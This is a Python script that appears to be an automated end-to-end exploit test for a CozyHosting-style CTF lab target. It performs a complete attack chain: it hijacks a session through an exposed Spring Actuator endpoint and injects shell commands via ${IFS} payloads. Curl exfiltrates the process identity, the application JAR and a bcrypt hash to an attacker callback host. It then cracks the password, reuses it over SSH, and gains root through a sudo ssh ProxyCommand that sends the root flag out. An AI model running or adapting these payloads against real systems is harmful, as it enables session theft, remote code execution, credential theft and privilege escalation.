#!/usr/bin/env python3
from __future__ import annotations

import io
import json
import os
import re
from pathlib import Path
import subprocess
import threading
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer

TARGET = os.environ.get("COZY_TARGET", "cozy-target")
BASE = f"http://{TARGET}"
EXPECTED = {
    "web": os.environ["COZY_EXPECTED_WEB_FLAG"],
    "user": os.environ["COZY_EXPECTED_USER_FLAG"],
    "root": os.environ["COZY_EXPECTED_ROOT_FLAG"],
}
received: dict[str, bytes] = {}
received_events = {name: threading.Event() for name in ("identity", "jar", "db", "root")}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class CallbackHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        name = self.path.strip("/")
        if name not in received_events:
            self.send_error(404)
            return
        received[name] = body
        received_events[name].set()
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, fmt, *args):
        return


callback = HTTPServer(("0.0.0.0", 8000), CallbackHandler)
threading.Thread(target=callback.serve_forever, daemon=True).start()
opener = urllib.request.build_opener(NoRedirect)


def request(path: str, *, method="GET", data: bytes | None = None, cookie: str | None = None):
    headers = {"User-Agent": "TryToPwn-CozyHosting-E2E/1.0"}
    if cookie:
        headers["Cookie"] = cookie
    if data is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with opener.open(req, timeout=20) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def form_post(path: str, values: dict[str, str], cookie: str):
    body = urllib.parse.urlencode(values).encode()
    return request(path, method="POST", data=body, cookie=cookie)


def wait_for(name: str, timeout=15):
    if not received_events[name].wait(timeout):
        raise AssertionError(f"target did not call back to attacker at /{name}")
    return received[name]


def inject(username: str, csrf: str, cookie: str):
    status, _ = form_post(
        "/executessh",
        {"host": "localhost", "username": username, "_csrf": csrf},
        cookie,
    )
    if status != 302:
        raise AssertionError(f"/executessh returned {status}, expected a redirect")


def run_ssh(password: str, remote_command: str, timeout=25):
    command = [
        "sshpass", "-p", password, "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        f"josh@{TARGET}", remote_command,
    ]
    env = dict(os.environ)
    env["HOME"] = "/tmp"
    return subprocess.run(command, text=True, capture_output=True, timeout=timeout, env=env)


def main():
    # The vulnerable management endpoints must be public, while the admin page is not.
    status, _ = request("/admin")
    assert status == 401, f"unauthenticated /admin returned {status}, expected 401"

    status, body = request("/actuator/health")
    assert status == 200 and b'"status":"UP"' in body, "Actuator health is not available"
    status, body = request("/actuator/sessions")
    assert status == 200, f"Actuator sessions returned {status}"
    sessions = json.loads(body)
    session_id = next((sid for sid, principal in sessions.items() if principal == "kanderson"), None)
    assert session_id, f"no seeded kanderson session found: {sessions!r}"
    cookie = f"JSESSIONID={session_id}"

    # Take over the real Spring Session and reach the authenticated dashboard.
    status, body = request("/admin", cookie=cookie)
    assert status == 200, f"stolen kanderson session did not open /admin: {status}"
    admin_html = body.decode("utf-8", "replace")
    assert "K. Anderson" in admin_html, "dashboard did not render the kanderson account"
    assert EXPECTED["web"] in admin_html, "Web checkpoint is missing from the protected host inventory"
    csrf_match = re.search(r'name="_csrf"\s+value="([^"]+)"', admin_html)
    assert csrf_match, "dashboard did not expose the session CSRF token"
    csrf = csrf_match.group(1)

    # Exercise the ordinary host-registration workflow before the exploit path.
    status, _ = form_post(
        "/addhost",
        {"hostname": "ci-node-01", "username": "deploy", "_csrf": csrf},
        cookie,
    )
    assert status == 302, f"normal Add Host flow returned {status}"
    status, body = request("/admin", cookie=cookie)
    assert status == 200 and b"ci-node-01" in body, "new host was not persisted in the workspace"

    # Prove the injected command runs as the real application service account.
    identity_payload = (
        ";id${IFS}|${IFS}curl${IFS}-fsS${IFS}-X${IFS}POST${IFS}"
        "--data-binary${IFS}@-${IFS}http://cozy-attacker:8000/identity;#"
    )
    inject(identity_payload, csrf, cookie)
    identity = wait_for("identity").decode("utf-8", "replace")
    assert "uid=1001(app)" in identity, f"unexpected command execution identity: {identity!r}"

    # Exfiltrate the actual executable JAR through the injected command, then inspect its properties.
    jar_payload = (
        ";curl${IFS}-fsS${IFS}-X${IFS}POST${IFS}--data-binary${IFS}"
        "@/app/cloudhosting-0.0.1.jar${IFS}http://cozy-attacker:8000/jar;#"
    )
    inject(jar_payload, csrf, cookie)
    jar_bytes = wait_for("jar")
    assert len(jar_bytes) > 100_000, f"unexpectedly small application JAR: {len(jar_bytes)} bytes"
    with zipfile.ZipFile(io.BytesIO(jar_bytes)) as archive:
        properties = archive.read("BOOT-INF/classes/application.properties").decode("utf-8")
    password_match = re.search(r"^spring\.datasource\.password=(.+)$", properties, re.MULTILINE)
    assert password_match and password_match.group(1) == "Vg&nvzAQ7XxR", "JAR did not contain the original PostgreSQL credential"

    # Use that recovered credential from the app process to query the loopback-only database.
    db_payload = (
        ";env${IFS}PGPASSWORD='Vg&nvzAQ7XxR'${IFS}psql${IFS}-h${IFS}127.0.0.1${IFS}"
        "-U${IFS}postgres${IFS}-d${IFS}cozyhosting${IFS}-Atc${IFS}"
        "\"SELECT${IFS}password${IFS}FROM${IFS}users${IFS}WHERE${IFS}name='admin'\""
        "${IFS}|${IFS}curl${IFS}-fsS${IFS}-X${IFS}POST${IFS}--data-binary${IFS}@-"
        "${IFS}http://cozy-attacker:8000/db;#"
    )
    inject(db_payload, csrf, cookie)
    admin_hash = wait_for("db").decode("ascii", "strict").strip()
    assert admin_hash.startswith("$2a$10$") and len(admin_hash) == 60, f"unexpected admin bcrypt hash: {admin_hash!r}"

    # Recover the original password offline from the bcrypt hash, then verify password reuse over SSH.
    import bcrypt
    candidates = [line.strip().encode() for line in Path(__file__).with_name("wordlist.txt").read_text().splitlines() if line.strip()]
    recovered = next((candidate.decode() for candidate in candidates
                      if bcrypt.checkpw(candidate, admin_hash.encode())), None)
    assert recovered == "manchesterunited", "admin bcrypt hash did not recover the expected reused password"

    user = run_ssh(recovered, "cat /home/josh/user.txt")
    assert EXPECTED["user"] in user.stdout, f"SSH did not return the exact User Flag: {user.stdout!r} {user.stderr!r}"

    sudo = run_ssh(recovered, "printf '%s\\n' 'manchesterunited' | sudo -S -p '' -l")
    assert "/usr/bin/ssh *" in sudo.stdout, f"josh does not have the expected sudo SSH rule: {sudo.stdout!r}"

    # ProxyCommand is executed locally by the SSH client as root. Send both
    # the effective identity and Root Flag to the independent attacker callback.
    root_command = (
        "printf '%s\\n' 'manchesterunited' | sudo -S -p '' "
        "/usr/bin/ssh -o ProxyCommand='sh -c \"id; cat /root/root.txt\" | "
        "curl -fsS -o /dev/null -X POST --data-binary @- http://cozy-attacker:8000/root' x"
    )
    root_result = run_ssh(recovered, root_command)
    print(f"Root ProxyCommand SSH exit: {root_result.returncode}")
    print(f"Root ProxyCommand SSH stdout: {root_result.stdout!r}")
    print(f"Root ProxyCommand SSH stderr: {root_result.stderr!r}")
    root_output = wait_for("root").decode("utf-8", "replace")
    assert "uid=0(root)" in root_output, f"ProxyCommand did not execute as root: {root_output!r}"
    assert EXPECTED["root"] in root_output, f"ProxyCommand did not disclose the exact Root Flag: {root_output!r}"

    print("PASS: public Actuator -> kanderson session takeover -> protected Web Flag ->")
    print("      real Bash injection as app -> JAR credential -> PostgreSQL bcrypt ->")
    print("      offline recovery -> SSH josh/User Flag -> sudo SSH ProxyCommand/Root Flag.")
    print(f"      JAR bytes: {len(jar_bytes)}; recovered database password length: {len(recovered)}.")
    callback.shutdown()


if __name__ == "__main__":
    try:
        main()
    finally:
        callback.shutdown()
